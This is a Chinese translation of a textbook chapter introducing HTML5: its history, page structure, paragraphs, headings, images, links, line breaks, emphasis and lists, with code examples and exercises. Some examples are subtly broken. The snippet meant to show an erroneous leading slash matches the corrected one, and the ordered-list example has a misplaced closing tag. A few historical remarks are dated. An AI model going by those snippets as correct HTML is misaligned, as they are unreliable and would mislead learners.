| 2.2 | 更多 HTML 元素 |
| 2.2.1 | 列表 |
| 2.2.2 | 表格 |
| 2.2.3 | 引用 |
| 2.2.4 | 预格式化文本 |
| 2.2.5 | 若干杂项元素 |
| 2.2.6 | 音频和视频 |
| 2.3 | Web 标准 |
| 2.3.1 | 为何遵循 Web 标准？ |
| 2.3.2 | W3C HTML 验证器 |
| 2.3.3 | 网页元数据 |

## 2.1 基础 HTML

在本节中，我们将讨论 HTML 和网页的基础知识，以及该语言的简史和它如何发展到今天的样子。在后续章节中，我们将深入探讨 HTML 语法的细节，以创建复杂的网页。

### 2.1.1 历史

自 1991 年由互联网创始人之一 Tim Berners-Lee 创建以来，HTML 一直是创建网页的主导语言。HTML 是一种由围绕内容的标记包围的文本内容组成的语言，这些标记指定了内容的含义。与许多语言一样，HTML 多年来经历了不同的版本和标准化过程：

- 1993 年：HTML 的初始官方提案规范，提交给 IETF 标准组。

- 1995 年：HTML 2.0 通过名为 RFC 1866 的出版物成为官方标准语言。

- 1996-97 年：HTML 3.2 标准化了包括表单、表格、图像映射和国际化在内的各种功能。

- 1997 年：W3C 标准组织提出 HTML 4，添加了样式表、脚本、框架、嵌入对象、国际化和残障人士无障碍访问功能。

- HTML 4.01 是该语言的最后一个主要版本，于 1999 年由 W3C 发布。当今网络上的大多数页面仍将 HTML 4.01 作为其声明的语言。

- 2000-01 年：W3C 提出 XHTML，这是一种基于名为 XML 的语言的更标准化的 HTML 分支。

- 2011-12 年：W3C 开发了 HTML5，这是一种雄心勃勃的 Web 语言新版本，旨在应对 Web 向应用程序和多媒体平台演变的趋势。

该语言有几个主要目标，这些目标在多年的演变中得以体现。每个新版本都致力于：添加新功能；改善互操作性，使 HTML 与所有主要浏览器、平台和设备兼容；并对所有类型的用户可访问，包括受视力和听力障碍影响的用户。

在本章中，我们将专注于 HTML5，这是一种较新创建的 HTML 方言。HTML5 比旧版本的 HTML 更现代、更严格，其语法更规范、更标准化。HTML5 比 HTML 的过去版本拥有更清晰、更精炼的目标集。虽然旧版 HTML 是一种用于描述文档内容、外观和行为的混合语言，但编写良好的 HTML5 选择仅专注于描述文档的内容和结构。描述文档应如何显示以及应如何行为的任务由与 HTML 交互的其他语言处理。

在撰写本文时，并非所有 Web 浏览器都能正确支持 HTML5 的每个新功能。出于这个原因，在整本教材中，当我们展示 HTML5 中的新功能时，我们会在该功能旁边放置官方 HTML5 "盾牌" 徽标：这样你就会知道，该功能可能无法在旧版浏览器用户那里正常工作。每个 Web 开发者都必须在使用最新功能和触达最广泛受众之间做出艰难的决定。

编写良好的网页具有以下职责划分：

- HTML 描述文档的内容。

- 样式表（使用名为 CSS 的语言编写）描述文档的外观。

- 脚本（使用 JavaScript 等语言编写）描述文档的行为。

我们将在本章和后续章节中详细学习 HTML 语法。示例 2.1 展示了一个完整 HTML 文档的初始示例。图 2.1 显示了将上述代码保存为名为 wonderfulworld.html 的文件并在 Firefox 浏览器中打开时的输出。

一般来说，你给 HTML 文件取什么名字并不重要，但有一个特定的文件名值得一提。大多数 Web 服务器将文件名 index.html（以及类似的名称，如 index.php、index.jsp 等）视为特定网站的主页。因此，如果你从 URL 中省略文件名，则假设文件名为 index.html。这很有用，因为例如，你可以告诉人们你的网站 URL 是 http://www.example.com/，当他们访问该 URL 时，实际上会看到 http://www.example.com/index.html 的内容。

```
<!DOCTYPE html>
<html>
<head>
<title>What a Wonderful World</title>
</head>
<body>
<h1>My first web page</h1>
<p>
A friend told me once that he thought the www
in URLs stood for what a wonderful world
(I think it does!).
</p>
</body>
</html>
```

### 示例 2.1 基础网页 wonderfulworld.html





![](img/b9238616310716971170a44e5b96fc70_33_0.png)

图 2.1 Firefox 浏览器中的基本网页外观

HTML 是一种丰富且复杂的语言，它不仅可以描述标准文本文档，还可以描述数据表格、用于向服务器发送信息的表单（例如从在线商店购买商品）、复杂图像和多媒体、交互式游戏等。由于该语言非常丰富，我们将分层学习它，在随后的几个章节中了解更多功能。在本章中，我们将学习构建文本内容和图像的基础知识。

**元素** 一段围绕文本内容的 HTML 标记，用于描述其在页面中的含义。

HTML 文档是一个以 .html 扩展名命名的文本文件。它包含文本内容和 HTML 标记，用于告诉浏览器如何构建该内容。内容是您希望用户看到的信息。标记由描述内容并告诉浏览器如何构建和显示内容的标签组成。

标签由尖括号括起来的小写标签名组成。

例如，段落由 <p> 标签表示。大多数标签成对出现，即一个开始标签（例如 <p>），后跟一些文本，再后跟一个结束标签（例如 </p>）。一对 HTML 标签及其封闭内容统称为元素。图 2.2 总结了 HTML 元素的基本语法。

![](img/b9238616310716971170a44e5b96fc70_33_1.png)

图 2.2 段落元素

HTML5 的语法允许某些元素在特定条件下省略其结束标签，但很难记住这些情况，依赖这种行为容易出错，因此我们将在示例中始终为元素包含适当的结束标签。

### 2.1.2 页面结构

HTML 页面的基本语法如示例 2.2 所示。本教材中我们编写的每个页面都将具有相同的基本结构。在本章后面以及本书其他地方展示代码示例时，我们将只显示页面的一个子集，即 body 中的相关内容。

```
<!DOCTYPE html>
<html>
<head>
<title>page title</title>
other resources or information about the page
</head>
<body>
page content
</body>
</html>
```

### 示例 2.2 基本 HTML 页面的语法模板

前两行是文档类型定义和开始 html 标签。DOCTYPE 行表示文档类型定义，即声明我们的页面使用 HTML5 语法编写；开始 html 标签指定页面的开始。如果我们希望页面符合 Web 标准，则需要这些行。因此，这两行将出现在本教材中每个网页的顶部，您可以将它们复制并粘贴到您编写的页面中。

页面的其余部分由两个主要部分组成：头部和主体。头部由 head 标签表示，包含页面的一般信息。主体由 body 标签表示，保存要显示的内容。

头部信息由浏览器使用，但不会在页面上显示。头部中最常见的元素是 title，它指定要在浏览器顶部栏中显示的标题文本。头部还包括要附加到页面的任何 CSS 样式表或 JavaScript 代码。（我们也将学习这些内容。）

### 2.1.3 块级元素

元素有两种类型：块级元素和内联元素。块级元素（如段落或项目符号列表）通常代表页面的重要部分，可以包含跨多行的大量内容。块级元素内部可以包含其他块级和内联元素，称为嵌套元素；例如，段落可以包含链接。浏览器为每个块级元素显示换行，并在其上下方设置垂直边距。在以下部分中，我们将展示几个可以放在页面 body 部分中的块级元素。

块级元素

网页上的重要项目（段落、列表等），在页面上占据一个矩形块空间。

### 段落 (p)

| 元素 | p |
|---|---|
| 描述 | 文本段落（块级） |
| 语法 | `<p>content</p>` |

网页的大部分内容都组织成段落。每个段落以 <p> 标签开始，以 </p> 标签结束。每个 p（如所有块级元素）都在其自身一行上显示，上下带有垂直边距。

Web 浏览器会显示尽可能多的段落内容以适应浏览器窗口，并将剩余内容换行。Web 浏览器会将段落中单词之间的任何空白折叠为单个空格。它会忽略您在单词之间放置的空格或换行符，并重新格式化文本，使单词和句子之间恰好有一个空格。示例 2.3 演示了几个段落以及浏览器中出现的结果输出。请注意，输出中的换行符和间距与 HTML 源代码中的无关。

```
<p>
You wake up at Seatac, SFO, LAX. You wake up at O'Hare, Dallas-Fort Worth, BWI. Pacific, Mountain, Central. Lose an hour, gain an hour. This is your life, and it's ending one minute at a time.
</p>
```

```
<p>
You wake up at Air Harbor International. If you wake up at a different time, in a different place, could you wake up as a different person?
</p>
```

你在 Seatac、SFO、LAX 醒来。你在 O'Hare、Dallas-Fort Worth、BWI 醒来。太平洋时区、山地时区、中部时区。失去一小时，获得一小时。这是你的生命，它正在一分钟一分钟地结束。

你在 Air Harbor International 醒来。如果你在不同的时间、不同的地点醒来，你能成为另一个人吗？

### 示例 2.3 段落

我们将在 HTML 代码中遵循一些间距和缩进的样式约定。我们通常用空行分隔块级元素，除非其内部内容非常短且适合单行。当段落文本跨多行时，我们将缩进它以指示嵌套。由于块级元素可以包含其他块级元素，我们将用换行和增加缩进来指示这种嵌套。

### 标题 (h1 - h6)

| 元素 | h1, h2, h3, h4, h5, h6 |
|---|---|
| 描述 | 用于标记/分隔页面部分的标题（块级） |
| 语法 | <h1>content</h1><h2>content</h2>...<h6>content</h6> |

标题用于标记页面内容的主要部分。共有六个级别的标题，从 h1 到 h6。1 级标题（h1）通常用于页面标题，2 级标题（h2）通常用于主要部分标题，3 级标题（h3）是 h2 元素的子部分，以此类推。较低级别的标题只应在下一级更高的标题下使用；例如，除非有前面的 h2 且 h3 表示该 h2 内部的子部分，否则不应使用 h3。以这种方式，标题代表了网页部分的层次结构。

为了反映这种层次结构，默认情况下浏览器以不同大小显示六个标题级别。h1 是最大的标题，h6 是最小的。在大多数浏览器中，h1 到 h3 的显示大小大于普通文本，h4 文本大约与普通文本大小相同，h5 和 h6 显示的标题文本小于普通文本。（稍后我们将学习如果需要如何更改此设置。）示例 2.4 演示了几个标题。

```
<h1>Traveler Times Newspaper</h1>
<h2>Latin America</h2>
<h3>Puerto Escondido: Sun, Surf, and Sands</h3>
<p>
Puerto Escondido is known for one of the world's
best surfing beaches, Playa Zicatela. ...
</p>
<h3>Tikal: Mayan Ruins in the Guatemalan Jungle</h3>
<p>
Tikal is the largest of the ancient ruined cities
of the Mayan civilization. ...
</p>
<h2>Europe</h2>
<h3>Drunk in Dublin</h3>
<p>
Throwin' back pints with the locals in Dublin this past
summer made me really appreciate the pub culture. ...
</p>
```

### 旅行者时报

### 拉丁美洲

### Puerto Escondido：阳光、冲浪与沙滩

Puerto Escondido 以拥有世界上最好的冲浪海滩之一、Playa Zicatela 而闻名。...

### Tikal：危地马拉丛林中的玛雅遗迹

Tikal 是玛雅文明最大的古代废墟城市之一。...

### 欧洲

### 醉在都柏林

去年夏天在都柏林和当地人一起喝啤酒，让我真正欣赏到了酒吧文化。

### 示例 2.4 标题（输出）

### 语义 HTML

一些 Web 开发人员会犯错误，根据每个标签在浏览器中的外观来选择标签。他们会做出诸如“当我将 h1 用作页面的主标题时，它看起来太大了，所以我将改用 h3”这样的决定。这种错误的思维方式会导致其他错误决策，例如创建一个空的 p 段落元素以在页面上的两个其他元素之间获得垂直间距。





## 语义化 HTML

根据内容含义而非页面期望外观来选择标签的最佳实践。

根据内容含义而非外观来选择标签的概念称为语义化 HTML。使用语义化 HTML 有许多重要原因。它被认为是更好的风格。它还使得非标准浏览器更容易理解内容。不要担心你的 h1 在屏幕上显得太大；标签的外观完全可以由网页开发者使用层叠样式表（CSS）自定义，我们将在下一章讨论。

精明的网页开发者反而根据内容是什么来选择标签，而不是根据它在浏览器中可能的外观。你应根据标题的内容及其前面的标题层级来选择标题的层级。最佳实践是给每个顶级标题使用 h1 标签，然后如果在该主题下创建子标题，就为它使用 h2。该 h2 的子标题将是 h3，以此类推。

## 水平线 (hr)

| 元素 | hr |
|---|---|
| 描述 | 水平线，一条用于分隔章节的线（块级元素） |
| 语法 | <hr /> |

水平线是一条通过在网页各部分之间放置水平线来分隔各部分的线。用于创建水平线的标签是 hr。

## 空元素

不包含任何文本内容的元素。

大多数 HTML 元素由开始标签、内部内容和结束标签组成。但 hr 不包含任何内容。这样的元素称为空元素或空标签元素。HTML5 为空元素使用特殊语法：它们由一个以 /> 自闭合的标签组成。

## <tag />

标签一次性打开和关闭，因此我们写 <hr />。示例 2.5 展示了水平线及其输出。在新的 HTML5 和一些其他旧版 HTML 中，结尾的 / 可以省略，例如 <hr>。但带 / 的语法更受推荐，并且与不同的网页浏览器和版本兼容性更好，因此我们将始终在示例中对空元素包含它。

并非每个标签都可以合法地用作自闭合空元素。表 2.1 给出了有效空元素的完整列表。我们将在后续内容中尽量指出哪些标签是空元素。

| area | base | br | col | hr |
|---|---|---|---|---|
| img | input | link | meta | param |

表 2.1 有效空元素

```
<p>
Puerto Escondido is known for one of the world's best surfing beaches, ...
</p>
<hr />
<h2>Europe</h2>
```

Puerto Escondido 以拥有世界上最好的冲浪海滩之一——Playa Zicatela 而闻名。...

## 欧洲

示例 2.5 水平线

## 注释

| 描述 | 注释（用于文档或“注释掉”文本） |
|---|---|
| 语法 | `<!-- text -->` |

`<!--` 和 `-->` 标签之间的任何文本都被视为注释。浏览器会忽略注释，不会在页面上显示。注释可用于文档页面或“注释掉”（禁用）其部分内容。示例 2.6 演示了注释。请注意，每个注释块内的内容不会出现在输出中。

```
`<!-- All article titles should be in h3 tags -->`
`<h3>Puerto Escondido: Sun, Surf, and Sand</h3>`
`<p>`
`Puerto Escondido is known for one of the world's`
`best surfing beaches, Playa Zicatela. ...`
`</p>`
`<!--`
`<h2>Europe</h2>`
`<h3>Drunk in Dublin</h3>`
`<p>`
`Throwin' back pints with the locals in Dublin this past`
`summer made me really appreciate the pub culture. ...`
`</p>`
`-->`
```

## Puerto Escondido：阳光、冲浪与沙滩

Puerto Escondido 以拥有世界上最好的冲浪海滩之一——Playa Zicatela 而闻名。...

## 示例 2.6 HTML 注释

关于注释语法有一个令人烦恼的注意事项：一旦用 `<!--` 标签打开注释，在闭合的 `-->` 标签之前，注释中不能再出现另一对连字符。我们在自己的页面中发现 `--` 序列最常见的地方是编写计算机代码（如 `i--`）时，或者文本使用 `--` 表示长破折号时。在这两种情况下注释掉文本时要特别小心。（本章后面，我们将展示一种不使用两个连字符来表示长破折号的方法。）

### 2.1.4 内联元素

一个*内联元素*，例如链接或图像，表示页面上的一个较小项目。每个内联元素都必须嵌套在块级元素内。内联元素可以包含其他内联元素，但不能包含任何块级元素。浏览器将每个内联元素与周围任何内容显示在同一行上。在以下部分中，我们将检查几个可放置在先前所示块级元素内的有用内联元素。

**内联元素**

网页上的一个较小项目（链接、图像等），它位于块级元素内。

## 图像 (img)

| 元素 | img |
| 描述 | 图像（内联） |
| 语法 | `<img src="URL" alt="description" />` |

俗话说一图胜千言；大多数网页使用图像来增强外观并呈现有用信息。你可以使用 img 标签向网页添加图像，这是另一个可立即关闭的空标签示例。示例 2.7 的输出显示了一张图像；它紧邻相邻文本显示，因为 img 是内联元素。

```
<p>
I wish I could snowboard as well as this guy:
<img src="images/snowboarder.jpg" alt="snowboarder" />
</p>
```

![](img/b9238616310716971170a44e5b96fc70_39_0.png)

我希望能像这家伙一样滑雪板滑得好：

## 示例 2.7 图像

## 属性

关于 HTML 元素的附加信息，放置在其开始标签内。

img 标签引入了一种新的 HTML 语法。属性是关于元素的附加信息，放置在该元素的开始标签内。属性名用小写字母编写，值用引号括起来。带属性的标签语法如示例 2.8 所示。

```
<tag attribute="value">content</tag>
```

## 示例 2.8 带属性元素的语法模板

一个元素可以有许多属性，用空格分隔。对于 img 这样的空元素，语法如示例 2.9 所示。

```
<tag attribute="value" attribute="value" />
```

## 示例 2.9 带多个属性的空元素语法模板

某些标签需要特定属性才能正常工作。例如，img 元素必须包含两个名为 src（图像所在的 URL）和 alt（供视障用户使用的图像内容替代文本表示）的属性。

图像不包含在 HTML 文档本身中，而是作为单独的文件存储。浏览器会先下载 HTML 文件，然后下载页面中使用的任何图像。

另一个必需属性是 alt，其值应为图像的简短描述。如果浏览器无法获取图像，它将显示 alt 文本代替。该属性是必需的，因为它使页面对无法看到图像的视障用户可访问。此类用户使用屏幕阅读器软件大声读出 alt 属性的值。

| 名称 | 值 | 描述 |
|---|---|---|
| src | URL | 图像文件的位置（必需） |
| alt | text | 如果图像无法加载时显示的替代文本（必需） |
| title | text | 描述图像的工具提示 |
| width | # 或 % | 图像宽度（以像素或窗口百分比计） |
| height | # 或 % | 图像高度（以像素或窗口百分比计） |

表 2.2 常用 img 属性

URL 有两种。*绝对 URL* 是完全指定的，包括 http 等协议、主机站点名称、文件所在的主机站点目录以及文件名。当图像与网页位于不同网站时，需要绝对 URL。例如，以下 URL 指向名为 i.imdb.com 的站点中名为 images/nb15/ 的目录下的图像：

**绝对 URL**
指向 Web 资源的完整 URL。

```
<img src="http://i.imdb.com/images/nb15/logo2.gif" alt="IMDB logo" />
```

**相对 URL**
相对于某个现有 URL 指定的部分 URL。

*相对 URL* 是相对于引用网页所在位置指定的。这些 URL 指向与引用网页属于同一网站的文件。相对 URL 与绝对 URL 的主要区别在于，相对 URL 省略了协议、站点名称以及直到页面所在目录的目录信息。在以下示例中，第一个 URL 指向当前页面同一目录下的文件，第二个指向当前页面目录下 images 子目录中的同一文件。

```
<img src="snowboarder.jpg" alt="snowboarder" />
<img src="images/snowboarder.jpg" alt="snowboarder" />
```

你也可以在相对 URL 中写 ..（两个点）来表示当前目录的父目录。例如，假设你的网页位于目录：http://www.example.com/pages/site/examples/index.html

如果使用以下方式指定图像：`<img src="../images/snowboarder.jpg" alt="snowboarder" />` 浏览器将在目录中查找图像：http://www.example.com/pages/images/

*img* 标签可以有其他可选属性。其中一个是 *title*，当用户将鼠标光标悬停在图像上时，其值会显示为工具提示。*title* 属性并非图像特有；本章中的许多元素如果需要工具提示，都可以有 *title* 属性。一些网页程序员会把 *alt* 和 *title* 搞混，部分原因是 Internet Explorer 错误地将 *alt* 值显示为工具提示。只需记住，*alt* 用于无障碍访问，*title* 用于工具提示。*width* 和 *height* 属性可以调整图像大小。它们的值可以以像素（如 "240"）或浏览器窗口大小的百分比（如 "33%"）来指定。默认情况下，图像按其实际大小显示；所以如果你希望图像就这样显示，就不需要指定宽度或高度。但指定它们可以帮助浏览器更



快速，因为它会在下载图像文件之前知道要为图像分配多少屏幕空间。示例 2.10 演示了设置了其他属性的图像。

```html
<p>
I wish I could snowboard as well as this guy:
<img src="images/snowboarder.jpg" alt="a snowboarder"
title="snowboarding picture from sierrasnowboard.com"
width="400" height="120" />
</p>
```

![](img/b9238616310716971170a44e5b96fc70_41_0.png)

我希望我能像这个家伙一样滑雪板滑得好：

### 示例 2.10 带有其他属性的图像

一些新的 Web 程序员错误地在相对 URL 前面加上一个前导 /。例如，考虑以下两个 URL，第一个指向名为 index.html 的网页，第二个指向名为 smiley.gif 的图像，该图像位于相对于网页的 images 子文件夹中：

```
http://www.example.com/mysite/files/index.html
http://www.example.com/mysite/files/images/smiley.gif
```

如果 index.html 的作者想要显示 smiley.gif，则以下做法是错误的：

```html
<img src="images/smiley.gif" alt="smiley face" />
```

问题在于前导 / 字符。浏览器在网站根目录的 images 子目录中查找文件 smiley.gif。浏览器尝试加载的路径是：

```
http://www.example.com/images/smiley.gif
```

如果浏览器无法获取图像文件，它将改为显示其 alt 文本，或者如果没有 alt 文本，则显示一个 X 图标。当你看到这种情况时，在浏览器中右键单击它并选择“查看图像”或“属性”，如图 2.3 所示。从那里你可以看到图像的完整 URL。以下是开发者意图的代码：

```html
<img src="images/smiley.gif" alt="smiley face" />
```

![](img/b9238616310716971170a44e5b96fc70_41_1.png)

### 图 2.3 Firefox 中的图像元素属性

## 链接 (a)

| 元素 | a |
| :--- | :--- |
| 描述 | 锚或链接（内联） |
| 语法 | `<a href="URL">content</a>` |

超链接（或简称链接）是一个网页到另一个网页的单向连接。链接是 Web 最简单但最关键的方面之一，因为链接允许用户在相关页面之间导航。a 元素（“anchor”的缩写）是 HTML 最重要、最常用的元素之一，用于指定指向另一个页面的链接。示例 2.11 显示了链接的代码。

```html
<p>
<a href="http://www.imdb.com/">IMDB</a> is
a great resource to find out information about movies.
</p>
```

IMDB 是查找电影信息的绝佳资源。

### 示例 2.11 链接

href 属性中指定的 URL（在上述代码中为 http://www.imdb.com/）称为链接的目标。如果单击链接，浏览器将导航到此目标网页。当鼠标悬停在链接上时，浏览器会在其底部状态栏中显示链接的目标 URL。就像图像的 src 属性一样，href 值可以是绝对 URL 或相对 URL。

| 名称 | 值 | 描述 |
| :--- | :--- | :--- |
| href | URL | 链接的目标 URL |

### 表 2.3 常用的 a 属性

a 元素内部的内容（上述中的 "IMDB"）是将在页面上显示的内容。默认情况下，浏览器会用下划线和不同的颜色（例如蓝色或紫色）显示链接文本。当用户将鼠标悬停在链接上时，浏览器还会将鼠标光标更改为手形。

图像也可以用作链接。为此，请将 img 元素放在 a 元素内部。示例 2.12 演示了这一点。

```html
<p>
<a href="http://www.imdb.com/">
<img src="http://i.imdb.com/images/nb15/logo2.gif" alt="IMDB logo" />
</a>
is a great resource to find information about movies.
</p>
```

![](img/b9238616310716971170a44e5b96fc70_42_0.png)

是查找电影信息的绝佳资源

### 示例 2.12 作为链接的图像

为了在图像上指示链接，许多浏览器（尽管不包括 Apple 的 Safari）会在其周围放置彩色边框，并在悬停时将鼠标光标更改为手形。如果你不喜欢边框，我们将在下一章学习如何删除它。

### 不要当菜鸟
选择描述性的链接文本

![](img/b9238616310716971170a44e5b96fc70_43_0.png)

许多网页都有带有非描述性文本的链接，例如“单击此处查看您的课程表”，其中单词“here”是链接。这是糟糕的 Web 设计。更好的设计是使用描述所链接页面的链接文本，例如，“请在 3 月 15 日之前查看您的课程表。”更好的做法是将重要的链接文本放在前面，例如，“课程表”（请在 3 月 15 日之前查看您的课程表！）"

这不仅更易于阅读，而且让用户一目了然地知道链接指向哪里，还能让搜索引擎更容易理解网页。如果 Google 之类的搜索引擎检查您的网站，它会看到该链接指向关于课程表的页面。这将使 Google 的算法更有可能在“课程表”查询的搜索结果中将您的链接排得更高。谁不想要更高的 Google 排名呢？

## 换行 (br)

| 元素 | br |
| 描述 | 换行（内联） |
| 语法 | <br /> |

正如我们在 p 元素部分所见，浏览器会忽略大多数元素中的换行符。你可以通过在元素内容中放置 br 标签来强制换行。这是另一个空标签的示例，因此它写作 <br />。示例 2.13 演示了 br 元素的用法及其生成的输出。请注意，即使该行源代码后面还有更多文本，br 标签也会结束一行，如段落代码中的第二行所示。

```html
<p>
Remember compliments you receive. <br />
Forget the insults. <br /> If you succeed
in doing this, tell me how.
</p>
```

记住你收到的赞美。
忘记侮辱。
如果你做到了这一点，告诉我怎么做到的。

### 示例 2.13 手动换行

### 不要当菜鸟
换行 ≠ 段落分隔

![](img/b9238616310716971170a44e5b96fc70_43_1.png)

一些程序员每当想在页面文本中换行时就滥用 br 标签。这是 br 标签的误用。手动换行并不是在段落中换行所必需的；浏览器会为你自动完成。此外，不要仅仅因为想在两段内容之间创建垂直空白空间就使用换行。示例 2.14 演示了这种不可取的技术，示例 2.15 显示了相同代码的更好版本。

```html
<p>
This is the first paragraph of my essay <br />
<br />
and this is the second paragraph, boy is it interesting <br />
<br />
and here is yet another paragraph,
probably the 3rd but I lost count
</p>
```

### 示例 2.14 滥用 br 标签

```html
<p>This is the first paragraph of my essay</p>
<p>and this is the second paragraph, boy is it interesting</p>
<p>
and here is yet another paragraph,
probably the 3rd but I lost count
</p>
```

### 示例 2.15 使用 p 标签修正的文本

这里有一个简单的经验法则：如果你连续放置两个 br 元素，你可能使用了不良样式。相反，将文本部分分离到独立的块级元素中，例如段落。我们将在第 4 章学习如何设置元素的边距，以在段落之间放置任意空白空间。

## 强调 (em, strong)

| 元素 | em | strong |
|---|---|---|
| 描述 | 强调（内联） | 强强调（内联） |
| 语法 | `<em>content</em>` | `<strong>...</strong>` |

em 和 strong 元素指定应强调的内容。默认情况下，浏览器通过将 em 元素的内容斜体化、将 strong 元素的内容加粗来显示它们。示例 2.16 演示了这两个元素。

```html
<p>
HTML is <em>really</em>, <strong>REALLY</strong> fun!
</p>
```

HTML 真的，非常有趣！

### 示例 2.16 强调

可能会诱人地将 em 视为“斜体”标签，将 strong 视为“粗体”标签，因为它们通常以这种方式显示。但重要的是要强调，标签不仅仅用于指示格式；它们用于指定内容的语义（含义）。em 和 strong 标签表明其内容应以某种方式由浏览器强调。浏览器可能会选择通过更改其颜色或增大文本大小来强调它们，而不是通过



使用粗体和斜体样式。（本章后面我们将学习如何精确地告诉浏览器你希望它如何强调这些元素。）

## 常见错误

标签嵌套不当。标签必须正确嵌套。换句话说，如果标签 'T1 包含标签 'T2 作为其内容的一部分，则内部标签 'T2 必须在外部标签 'T1 关闭之前关闭。示例 2.17 展示了嵌套不当的标签。

```
<p>
 HTML is <em>really, <strong>Really</em>,
 REALLY</strong> fun!
</p>
```

## 示例 2.17 常见错误：HTML 元素嵌套不当

浏览器按照我们的意图呈现文本：单词 REALLY 以粗体但不以斜体格式显示。我们会遇到许多这样的情况，即使 HTML 内容无效，浏览器也会尽力显示页面。但有效是一件好事，因此获得相同效果的更好方法如示例 2.18 所示。

```
<p>
 HTML is <em>really, <strong>Really</strong></em>,
 <strong>REALLY</strong> fun!
</p>
```

## 示例 2.18 修正后的元素嵌套

## 自我检查

- 1. HTML 应该（和不应该）如何在网页中使用？旧版 HTML 与 HTML5 之间有哪些区别？

- 2. 作者为以下 HTML 内容选择的标签有什么问题？
```
<body>
 <h2>Traveler Times</h2>
 <h4>Puerto Escondido: Sun, Surf, and Sand</h4>
 <h6>
 Known for one of the world's best beaches, Playa Zicatela. ...
 <br /> <br />
 I was there and had a blast! It was a lot of fun.
 </h6>
 <h3>Europe</h3>
 <h5>Drunk in Dublin</h5>
 <h6>
 Throwing back pints with the locals in Dublin this past <br />
 summer made me really appreciate the pub culture.
 </h6>
</body>
```

- 3. 块级元素和内联元素有什么区别？分别举一个例子。

- 4. 元素和属性有什么区别？举一个需要属性的元素的例子。

## 2.2 更多 HTML 元素

让我们继续介绍 HTML，学习一些新的有用元素。本节中的元素将用于创建列表和表格、引用、计算机源代码以及预格式化文本等内容。

### 2.2.1 列表

许多网页包含项目列表，例如项目符号列表或编号列表。HTML 有三种列表类型：无序（项目符号）列表、有序（编号）列表和定义列表。我们将在以下部分讨论前两种类型。

#### 无序列表 (ul, li)

| 元素 | ul | li |
|---|---|---|
| 描述 | 无序列表（块级） | 列表项（块级） |
| 语法 | `<ul> <li>content</li> ... <li>content</li> </ul>` | `<li>content</li>` |

无序列表包含顺序不重要的项目，例如待办事项清单或购物清单。要在 HTML 中创建无序列表，请使用 `ul` 和 `li` 元素（两者均为块级元素）。`ul` 元素表示整个项目列表，而 `li` 元素表示列表中的单个项目。示例 2.19 演示了一个无序列表。

```
<p>Angelina J.'s To-Do List:</p>
<ul>
<li>Adopt baby from third world country.</li>
<li>Star in sci-fi adventure flick.</li>
<li>Go on motorcycle ride with Brad Pitt.</li>
<li>Chill at mansion in Namibia.</li>
</ul>
```

![](img/b9238616310716971170a44e5b96fc70_46_0.png)

#### 示例 2.19 无序列表

尽管有人声称无序列表中顺序不应重要，但浏览器会忠实地按照你从上到下指定的顺序显示列表项。如果单个项目跨越多行，后续行的文本将以与第一行相同的缩进级别换行。不允许空列表；列表必须至少包含一个项目才能被视为正确的 HTML。

#### 常见错误

创建列表时，很容易过于专注于创建列表元素而忘记为列表添加闭合标签。但是，如果你忘记关闭列表，所有后续内容都将被视为列表的一部分，因此将缩进到列表项文本的级别，如示例 2.20 所示。

```
<p>Angelina J.'s To-Do List:</p>
<ul>
<li>Adopt baby from third world country.</li>
<li>Star in sci-fi adventure flick.</li>
...</li>
</ul>
<p>Brad P.'s To-Do List...</p>
```

- 安吉丽娜·J 的待办事项列表：
  - * 从第三世界国家领养婴儿
  - * 主演科幻冒险电影
- 布拉德·P 的待办事项列表...

#### 示例 2.20 常见错误：忘记关闭列表

如果在列表后看到这种奇怪的行为，原因可能是你忘记关闭列表。要修复它，请向上追溯页面，直到找到奇怪缩进开始的位置，或使用本章后面将展示的 HTML 验证器。

#### 有序列表 (ol, li)

| 元素 | ol |
|---|---|
| 描述 | 有序或编号列表（块级） |
| 语法 | `<ol><br><li>content</li><br><li>content</li><br>...<br><li>content</li><br></ol>` |

有序列表是指项目顺序重要的列表，例如一组路线、食谱步骤或前十名列表。有序列表由 ol 和 li 元素指定，其中 ol 表示整个带编号的项目列表。示例 2.21 演示了一个有序列表。

```
<p>Burbank Airport to Mulholland Drive:</p>
<ol>
<li>Go west on Hollywood Way.</li>
<li>Go north on US-101.</li>
<li>Take I-405 South toward Santa Monica.</li>
</li>
Take exit for Skirball Center Drive
towards Mulholland Dr.
</li>
</ol>
```

- 从伯班克机场到穆霍兰德大道：
- 1. 沿好莱坞大道向西行驶：
- 2. 沿 US-101 向北行驶。
- 3. 沿 I-405 南行方向前往圣莫尼卡。
- 4. 取斯基尔球中心大道出口，前往穆霍兰德大道

#### 示例 2.21 有序列表

请注意，与其他块级元素一样，浏览器会忽略最后一个 li 元素中的空格和换行，并自行决定如何分隔每个列表项中的单词。

无序列表的默认外观是在每个列表项前使用实心圆点项目符号。有序列表的默认值为每个列表项提供数字，例如 1、2、3、4 等。列表的缩进量由其填充决定，我们将在布局章节中讨论。

#### 嵌套列表

列表可以包含其他列表。要在一个列表中嵌套另一个列表，你需要在列表项元素（即 li 元素）内定义子列表。列表项可以包含相同或不同类型的子列表。示例 2.22 演示了一个嵌套列表。

```
<p>Categories of Eaters:</p>
<ol>
<li>Omnivores: Eats both plants and animals
<ul>
<li>Most humans</li>
<li>Pigs</li>
</ul>
</li>
<li>Herbivores: Eats plants</li>
<li>Carnivores: Eats animals</li>
</ol>
```

- 食者类别：
- 1 杂食动物：既吃植物也吃动物
  - o 大多数人类
  - o 猪
- 2 食草动物：吃植物
- 3 食肉动物：吃动物

#### 示例 2.22 嵌套列表

#### 常见错误

嵌套列表位置不当

![](img/b9238616310716971170a44e5b96fc70_49_0.png)

在一个列表中嵌套另一个列表时，子列表必须在父列表项的开始标签之后定义，并在父项的结束标签之前关闭。列表嵌套中的两个常见错误是过早关闭父列表的项元素，以及忘记完全关闭封闭的列表项。这两个错误均按顺序在示例 2.23 中演示。

```
<ul>
<li>Simpsons:</li>
<ul>
<li>Bart</li>
<li>Lisa</li>
</ul>
</li>
<li>Family Guy:</li>
<ul>
<li>Peter</li>
<li>Lois</li>
</ul>
</li>
</ul>
```

#### 示例 2.23 常见错误：嵌套列表位置不当

尽管某些浏览器仍能正确显示这些列表，但这仍然是无效的 HTML。ul 不能直接包含另一个 ul 这一事实说明并非每个元素都允许包含每个其他元素。本章末尾的参考资料部分链接到一个页面，其中列出了允许包含哪些元素的完整列表。

#### 定义列表 (dl, dt, dd)

| 元素 | dl | dt | dd |
|---|---|---|---|
| 描述 | 定义列表（块级） | 术语（块级） | 描述/定义（块级） |
